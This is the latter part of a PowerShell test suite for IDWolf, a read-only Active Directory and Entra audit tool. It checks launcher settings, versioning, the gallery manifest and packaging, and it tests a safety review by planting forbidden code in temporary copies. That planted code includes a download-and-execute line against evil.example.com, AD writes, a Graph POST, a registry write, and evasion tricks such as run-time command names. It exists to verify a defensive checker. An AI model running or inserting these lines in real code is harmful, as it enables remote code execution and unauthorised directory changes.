        Assert-True ($o5 -match 'Then \(A analyze, Z zip, S stop\)\s+S' -and $o5 -match 'AI summary \(S skip, A ask, D dry-run\)' -and $o5 -match 'Cancelled: nothing collected' -and $st.launcher.Next -eq 'Z' -and $st.launcher.LastRun -eq '2') "single collection: settings screen, Then = S, not remembered, AI step once Then = A: $(if ($o5 -notmatch 'Cancelled: nothing collected') { $o5 })"
        # A state file from before the renumbering remembers the full AD run as 5.
        Save-IDWolfState -Section launcher -Values @{ LastRun = '5' }
        $oM = (@('n', 'Q') -join "`n") | & $wizExe -NoProfile -ExecutionPolicy Bypass -File (Join-Path $root 'Start-IDWolf.ps1') 2>&1 | Out-String
        Assert-True ($oM -match 'Last time: full AD run' -and (Read-IDWolfState).launcher.LastRun -eq '1') "an old LastRun 5 reads as the full AD run, now 1: $(if ($oM -notmatch 'full AD run') { $oM })"
        $oC = (@('n', 'S', '2', 'Q') -join "`n") | & $wizExe -NoProfile -ExecutionPolicy Bypass -File (Join-Path $root 'Start-IDWolf.ps1') 2>&1 | Out-String
        Assert-True ($oC -match 'Remembered answers deleted' -and -not (Test-Path -LiteralPath $statePath)) 'launcher [S] 2 deletes the remembered answers'

        # Default settings [S]: set on their screen (Enter saves), kept apart from the answers.
        $oS = (@('S', '1', '5', 'contoso.example', '7', 'S', '', 'Q') -join "`n") | & $wizExe -NoProfile -ExecutionPolicy Bypass -File (Join-Path $root 'Start-IDWolf.ps1') 2>&1 | Out-String
        $st = Read-IDWolfState
        Assert-True ($oS -match 'Default settings saved' -and $st.defaults.Tenant -eq 'contoso.example' -and $st.defaults.Next -eq 'S' -and $st.defaults.Ai -eq 'A' -and -not $st.launcher.ContainsKey('Tenant')) "[S] saves the default settings, not as remembered answers: $(if ($oS -notmatch 'Default settings saved') { $oS })"
        # Gentle pacing: turning it on ([3]) reveals the millisecond field ([4]); labels carry
        # the [AD] / [Entra] prefix. Leaves Tenant/Next from $oS as they were.
        $oG = (@('S', '1', '', '3', 'y', '4', '350', '', 'Q') -join "`n") | & $wizExe -NoProfile -ExecutionPolicy Bypass -File (Join-Path $root 'Start-IDWolf.ps1') 2>&1 | Out-String
        $st = Read-IDWolfState
        Assert-True ($st.defaults.Gentle -eq 'y' -and $st.defaults.ThrottleMs -eq '350' -and $oG -match '\[AD\] Gentle pacing' -and $oG -match '\[AD\] Gentle pause \(ms\)' -and $oG -match '\[Entra\] Tenant' -and $st.defaults.Tenant -eq 'contoso.example') "gentle pause field appears when gentle is on, labels are prefixed [AD]/[Entra]: $(if ($st.defaults.ThrottleMs -ne '350') { $oG })"

        # A collection asks whether to use them: yes skips the questions, the settings screen
        # shows them, and nothing is saved as a remembered answer.
        $oU = (@('2', '', 'Q', 'Q') -join "`n") | & $wizExe -NoProfile -ExecutionPolicy Bypass -File (Join-Path $root 'Start-IDWolf.ps1') 2>&1 | Out-String
        $st = Read-IDWolfState
        Assert-True ($oU -match 'Default settings: tenant contoso\.example, device-code sign-in no, then stop' -and $oU -match '\(default settings\)' -and $oU -match 'Tenant \(empty = sign-in default\)\s+contoso\.example' -and $oU -match 'Cancelled: nothing collected' -and -not $st.launcher.ContainsKey('Tenant')) "a run with the default settings goes straight to the settings screen: $(if ($oU -notmatch 'Cancelled: nothing collected') { $oU })"
        # No: the usual questions, the default settings are not used.
        $oN = (@('n', '2', 'n', '', '', 'n', 'Z', 'Q', 'Q') -join "`n") | & $wizExe -NoProfile -ExecutionPolicy Bypass -File (Join-Path $root 'Start-IDWolf.ps1') 2>&1 | Out-String
        Assert-True ($oN -match 'Tenant \(empty = sign-in default\)\s+\(none\)' -and $oN -match 'Cancelled: nothing collected' -and $oN -notmatch '\(default settings\)') "declining the default settings asks the questions: $(if ($oN -notmatch 'Cancelled: nothing collected') { $oN })"
        # Repeating the last run doesn't ask about them.
        $oP = (@('', 'Q', 'Q') -join "`n") | & $wizExe -NoProfile -ExecutionPolicy Bypass -File (Join-Path $root 'Start-IDWolf.ps1') 2>&1 | Out-String
        Assert-True ($oP -match 'as last time' -and $oP -notmatch 'Use the default settings') "repeating the last run doesn't offer the default settings: $(if ($oP -match 'Use the default settings') { $oP })"
        # [S] 2 keeps them; [S] 1 then X deletes them.
        $oK = (@('n', 'S', '2', 'Q') -join "`n") | & $wizExe -NoProfile -ExecutionPolicy Bypass -File (Join-Path $root 'Start-IDWolf.ps1') 2>&1 | Out-String
        $st = Read-IDWolfState
        Assert-True ($oK -match 'default settings are kept' -and $st.defaults.Tenant -eq 'contoso.example' -and -not $st.launcher.ContainsKey('LastRun')) "[S] 2 forgets the answers and keeps the default settings: $(if ($oK -notmatch 'default settings are kept') { $oK })"
        # The analyzer wizard on its own (6) offers the AI step of the default settings; taken,
        # it is not remembered as the wizard's own answer.
        Save-IDWolfState -Section defaults -Values @{ Ai = 'D' }
        $wizHtml2 = Join-Path $tmp 'wiz_defaults.html'
        $oA = (@($wizDemo, $wizHtml2, 'n', 'n', 'n', 'n', '', '') -join "`n") | & $wizExe -NoProfile -ExecutionPolicy Bypass -File (Join-Path $root 'IDWolf.ps1') 2>&1 | Out-String
        $st = Read-IDWolfState
        Assert-True ($oA -match 'Default settings: AI step dry-run' -and $oA -match 'AiMode\s+dryrun' -and (Test-Path -LiteralPath $wizHtml2) -and -not $st.analyzer.ContainsKey('AiMode') -and $st.analyzer.Snapshot -eq $wizDemo) "analyzer wizard uses the AI step of the default settings without remembering it: $(if ($oA -notmatch 'AiMode\s+dryrun') { $oA })"
        $oX = (@('S', '1', 'X', 'Q') -join "`n") | & $wizExe -NoProfile -ExecutionPolicy Bypass -File (Join-Path $root 'Start-IDWolf.ps1') 2>&1 | Out-String
        Assert-True ($oX -match 'Default settings deleted' -and (Read-IDWolfState).defaults.Count -eq 0) '[S] 1 then X deletes the default settings'
    }
    finally { Pop-Location }
}
finally { $env:IDWOLF_STATE_DIR = $oldStateDir; $env:GEMINI_API_KEY = $oldGeminiKey; $env:IDWOLF_NO_UPDATE_CHECK = $oldNoUpd }

# ------------------------------------------------------------ one version, written down once
Write-Host "[version]"
$verLine = Select-String -LiteralPath (Join-Path $root 'IDWolf.ps1') -Pattern '^\s*\$script:IDWolfVersion\s*=\s*"([^"]+)"' | Select-Object -First 1
$toolVer = if ($verLine) { $verLine.Matches[0].Groups[1].Value } else { '' }
Assert-True ($toolVer -match '^\d+\.\d+$') "version: IDWolf.ps1 holds the one version constant (got '$toolVer')"
foreach ($vf in 'Collect-ADSnapshot.ps1', 'Collect-EntraSnapshot.ps1', 'Start-IDWolf.ps1', 'Export-PasswordQuality.ps1', 'Export-BloodHound.ps1', 'Invoke-IDWolfScheduled.ps1') {
    $vt = Get-Content -LiteralPath (Join-Path $root $vf) -Raw
    Assert-True ($vt -notmatch '(?m)^\s*\$script:\w*Version\s*=\s*[''"]\d') "version: $vf does not keep a second copy of the number"
}
# Each collector reads that one constant out of IDWolf.ps1 and falls back to 'unknown' when it was
# copied on its own. What a real collection writes into meta.collectorVersion is checked
# end to end by tests\Test-CollectorMock.ps1.
foreach ($vf in 'Collect-ADSnapshot.ps1', 'Collect-EntraSnapshot.ps1') {
    $vt = Get-Content -LiteralPath (Join-Path $root $vf) -Raw
    Assert-True ($vt -match "\`$script:CollectorVersion = 'unknown'" -and $vt -match '\$script:IDWolfVersion\\s\*=\\s\*"\(\[\^"\]\+\)"') "version: $vf reads the number from IDWolf.ps1, with 'unknown' as the fallback"
}

# ------------------------------------------------------------ module manifest (PowerShell Gallery)
Write-Host "[module manifest]"
$psd1 = Import-PowerShellDataFile -LiteralPath (Join-Path $root 'IDWolf.psd1')
Assert-True ([string]$psd1.ModuleVersion -eq $toolVer) "manifest: ModuleVersion matches IDWolf.ps1 (psd1 '$($psd1.ModuleVersion)', script '$toolVer')"
Assert-True ($psd1.RootModule -eq 'IDWolf.psm1' -and [string]$psd1.PowerShellVersion -eq '5.1') 'manifest: IDWolf.psm1 is the root module and 5.1 is the floor'
Assert-True (@($psd1.CmdletsToExport).Count -eq 0 -and @($psd1.VariablesToExport).Count -eq 0 -and @($psd1.AliasesToExport).Count -eq 0) 'manifest: exports nothing but functions, never a wildcard'
Assert-True (@($psd1.RequiredModules).Count -eq 0) 'manifest: no RequiredModules, so the analyzer installs without RSAT or Graph'
Assert-True ($psd1.PrivateData.PSData.ProjectUri -and $psd1.PrivateData.PSData.LicenseUri -and @($psd1.PrivateData.PSData.Tags).Count -ge 5) 'manifest: project, licence and tags are filled in for the gallery'

# The module adds names, not behaviour: one wrapper per script, no second implementation.
$psm1Text = Get-Content -LiteralPath (Join-Path $root 'IDWolf.psm1') -Raw
$psm1Funcs = @([regex]::Matches($psm1Text, '(?m)^function\s+([\w\-]+)\s*\{') | ForEach-Object { $_.Groups[1].Value })
Assert-True (@(Compare-Object $psm1Funcs @($psd1.FunctionsToExport)).Count -eq 0) "manifest: FunctionsToExport and the functions in IDWolf.psm1 are the same set ($($psm1Funcs.Count) / $(@($psd1.FunctionsToExport).Count))"
Assert-True ($psm1Text -notmatch '(?m)^\s*Export-ModuleMember') 'module: no Export-ModuleMember call, the manifest is the only export list'
$wrapped = @([regex]::Matches($psm1Text, "Join-Path \`$PSScriptRoot '([\w\-]+\.ps1)'") | ForEach-Object { $_.Groups[1].Value } | Sort-Object -Unique)
Assert-True ($wrapped.Count -ge 8) "module: every wrapper invokes a script by name ($($wrapped.Count) found)"
foreach ($w in $wrapped) { Assert-True (Test-Path -LiteralPath (Join-Path $root $w)) "module: $w, invoked by a wrapper, exists" }

# A new top-level file has to be added to the package list by hand: a wildcard over the
# repository root would ship real snapshots from output\ and the private notes.
$pkgText = Get-Content -LiteralPath (Join-Path $root 'packaging\Build-GalleryPackage.ps1') -Raw
foreach ($f in @(Get-ChildItem -LiteralPath $root -File | Where-Object { @('.ps1', '.psm1', '.psd1', '.cmd') -contains $_.Extension.ToLower() })) {
    Assert-True ($pkgText -match [regex]::Escape("'$($f.Name)'")) "packaging: $($f.Name) is on the list of files the gallery package ships"
}
Assert-True ($pkgText -notmatch "(?m)^\s*'tests[\\/]") 'packaging: nothing from tests is ever packaged'

# ------------------------------------------------------------ output exposure (read-only ACL look)
Write-Host "[output exposure]"
$expDir = Join-Path $tmp 'exposed'
New-Item -ItemType Directory -Force $expDir | Out-Null
Assert-True (@(Get-OutputExposure (Join-Path $expDir 'report.html')) -is [array]) 'output exposure: a folder nobody broad can read gives an empty list, no exception'
Assert-True (@(Get-OutputExposure '').Count -eq 0 -and @(Get-OutputExposure (Join-Path $tmp 'no\such\folder\x.html')).Count -eq 0) 'output exposure: no path and an unreadable folder stay silent'
if ((Get-Command Set-Acl -ErrorAction SilentlyContinue) -and (Get-Command Get-Acl -ErrorAction SilentlyContinue)) {
    $aclSet = $false
    try {
        $expAcl = Get-Acl -LiteralPath $expDir
        $expAcl.AddAccessRule((New-Object System.Security.AccessControl.FileSystemAccessRule(
                    (New-Object System.Security.Principal.SecurityIdentifier('S-1-1-0')), 'Read', 'Allow')))
        Set-Acl -LiteralPath $expDir -AclObject $expAcl -ErrorAction Stop
        $aclSet = $true
    }
    catch { $aclSet = $false }
    if ($aclSet) {
        $expWho = @(Get-OutputExposure (Join-Path $expDir 'report.html'))
        Assert-True ($expWho.Count -ge 1) "output exposure: an Everyone ACE on the output folder is reported (got $($expWho -join '; '))"
    }
    else { Write-Host '  (Everyone ACE check skipped: this host would not let the test set it)' -ForegroundColor DarkGray }
}

# ------------------------------------------------------------ safety review
Write-Host "[repadmin backup]"
# Real /showbackup output: the naming context on one line, its attribute rows on the next.
$ast = [System.Management.Automation.Language.Parser]::ParseFile((Join-Path $root 'Collect-ADSnapshot.ps1'), [ref]$null, [ref]$null)
$fn = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq 'Get-RepadminBackupTime' }, $true)
Invoke-Expression $fn.Extent.Text
$sb = @('Repadmin: running command /showbackup against full DC localhost', '', 'Loc.USN  Originating DSA  Org.USN  Org.Time/Date  Ver Attribute', '', 'DC=ForestDnsZones,DC=test,DC=com', '',
    '  12789      00000000-0000-0000-0000-000000000001     12789 2026-09-30 13:02:08    1 dSASignature', '', 'DC=test,DC=com', '',
    '  12785      00000000-0000-0000-0000-000000000001     12785 2026-10-02 04:15:00    1 dSASignature', '')
$bk = Get-RepadminBackupTime -Lines $sb -DomainDn 'DC=test,DC=com'
Assert-True ($bk -and $bk.Year -eq 2026 -and $bk.Month -eq 10 -and $bk.Day -eq 2) 'repadmin: backup date read from the row under the domain naming context'
Assert-True ($null -eq (Get-RepadminBackupTime -Lines $sb -DomainDn 'DC=other,DC=com')) 'repadmin: no date for a domain that is not in the output'
Assert-True ($null -eq (Get-RepadminBackupTime -Lines @('DC=test,DC=com', '', 'never backed up', 'DC=x,DC=y', '  1 2026-01-01 00:00:00') -DomainDn 'DC=test,DC=com')) 'repadmin: another naming context row is not taken for the domain'
Write-Host "[safety]"
$safetyOut = & (Join-Path $root 'Test-IDWolfSafety.ps1') -Quiet 6>&1 2>&1 | Out-String
Assert-True ($LASTEXITCODE -eq 0) "safety review passes on the shipped code: $($safetyOut.Trim())"
# The review must catch code that writes to AD, downloads, or hides what it runs.
$tamper = Join-Path $tmp 'tampered'; New-Item -ItemType Directory -Force (Join-Path $tamper 'lib') | Out-Null
Copy-Item (Join-Path $root '*.ps1') $tamper; Copy-Item (Join-Path $root 'lib\*.ps1') (Join-Path $tamper 'lib')
Add-Content (Join-Path $tamper 'lib\Common.ps1') "`nfunction Invoke-Helper { Set-ADUser -Identity x -Description y; iex (New-Object Net.WebClient).DownloadString('http://evil.example.com/p'); Invoke-MgGraphRequest -Method POST -Uri 'https://graph.microsoft.com/v1.0/users'; Invoke-CimMethod -ClassName StdRegProv -MethodName SetDWORDValue -Arguments @{}; Invoke-Item -LiteralPath x.exe }"
$tamperOut = & (Join-Path $tamper 'Test-IDWolfSafety.ps1') -Quiet 6>&1 2>&1 | Out-String
$tamperExit = $LASTEXITCODE
Assert-True ($tamperExit -eq 1 -and $tamperOut -match 'Set-ADUser changes the directory' -and $tamperOut -match 'iex is not allowed' -and $tamperOut -match 'evil\.example\.com' -and $tamperOut -match 'not a GET' -and $tamperOut -match 'not a registry read' -and $tamperOut -match 'Invoke-Item outside lib') 'safety review catches an AD write, iex, a download, a Graph POST, a registry write over CIM and Invoke-Item outside the report opener'
# Ways around the command list: a name built at run time, code from text, .NET directory and process
# calls. The copy sits under a "tests" folder, which must not hide the shipped files from the review.
$tamperB = Join-Path $tmp 'tests\copy'; New-Item -ItemType Directory -Force (Join-Path $tamperB 'lib') | Out-Null
Copy-Item (Join-Path $root '*.ps1') $tamperB; Copy-Item (Join-Path $root 'lib\*.ps1') (Join-Path $tamperB 'lib')
Add-Content (Join-Path $tamperB 'lib\Common.ps1') @'

function Invoke-Helper2 {
    $n = 'Set-AD' + 'User'; & $n -Identity x
    & "Remove-$('ADObject')" x
    $sb = [scriptblock]::Create('x')
    $de = New-Object System.DirectoryServices.DirectoryEntry('LDAP://x'); $de.CommitChanges()
    [System.Diagnostics.Process]::Start('cmd')
}
'@
$tamperOutB = & (Join-Path $tamperB 'Test-IDWolfSafety.ps1') -Quiet 6>&1 2>&1 | Out-String
$tamperExitB = $LASTEXITCODE
Assert-True ($tamperExitB -eq 1 -and $tamperOutB -match 'runs \$n, which this file never sets' -and $tamperOutB -match 'command name built at run time' -and $tamperOutB -match 'Script block built from text' -and $tamperOutB -match 'Directory write through \.NET' -and $tamperOutB -match 'Process started from \.NET') "safety review catches dynamic command names, scriptblocks from text and .NET writes, also under a tests folder: $($tamperOutB.Trim())"

Remove-Item -Recurse -Force $tmp
Write-Host ""
if ($script:Failures -gt 0) { Write-Host "$script:Failures FAILED, $script:Passed passed" -ForegroundColor Red; exit 1 }
Write-Host "All $script:Passed assertions passed" -ForegroundColor Green
